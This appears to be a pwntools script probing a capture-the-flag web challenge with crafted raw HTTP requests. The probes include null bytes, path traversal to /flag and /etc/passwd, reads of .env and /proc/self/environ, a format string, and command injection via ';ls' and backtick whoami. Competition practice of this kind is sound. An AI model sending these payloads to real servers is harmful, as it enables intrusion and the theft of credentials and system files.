#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test(data, desc):
    print(f"\n{desc}:")
    try:
        io = remote(HOST, PORT, level='error')
        io.send(data)
        response = io.recvall(timeout=2)
        io.close()
        if response:
            lines = response.split(b'\n')
            print(f"  Response: {lines[0]}")
            if b"flag" in response.lower() or b"ctf" in response.lower():
                print(f"  [!] INTERESTING: {response}")
        else:
            print(f"  No response")
        return response
    except Exception as e:
        print(f"  Error: {e}")
        return b""

# Test null bytes
test(b"GET /\x00 HTTP/1.1\r\nHost: test\r\n\r\n", "Null byte in path")
test(b"GET / HTTP/1.1\r\nHost: test\x00\r\n\r\n", "Null byte in host")
test(b"GET /flag\x00 HTTP/1.1\r\nHost: test\r\n\r\n", "Null byte after flag")

# Test path traversal
test(b"GET /../flag HTTP/1.1\r\nHost: test\r\n\r\n", "Path traversal")
test(b"GET /../../etc/passwd HTTP/1.1\r\nHost: test\r\n\r\n", "Path traversal to passwd")

# Test special endpoints
for path in ["flag", "flag.txt", ".env", "config", "secret", "/proc/self/environ"]:
    test(f"GET /{path} HTTP/1.1\r\nHost: test\r\n\r\n".encode(), f"Path: /{path}")

# Test HTTP/0.9 (very simple, might bypass some checks)
test(b"GET /flag\r\n\r\n", "HTTP/0.9 style")

# Test long version string
test(b"GET / HTTP/" + b"1"*1000 + b"\r\nHost: test\r\n\r\n", "Long HTTP version")

# Test format string
test(b"GET /%s%s%s%s HTTP/1.1\r\nHost: test\r\n\r\n", "Format string in path")

# Test command injection attempts
test(b"GET /;ls HTTP/1.1\r\nHost: test\r\n\r\n", "Command injection attempt")
test(b"GET /`whoami` HTTP/1.1\r\nHost: test\r\n\r\n", "Command injection with backticks")

# Try different case for HTTP
test(b"get / http/1.1\r\nhost: test\r\n\r\n", "Lowercase HTTP")

# Try accessing root with different methods
test(b"HEAD / HTTP/1.1\r\nHost: test\r\n\r\n", "HEAD method")
test(b"OPTIONS / HTTP/1.1\r\nHost: test\r\n\r\n", "OPTIONS method")
test(b"TRACE / HTTP/1.1\r\nHost: test\r\n\r\n", "TRACE method")
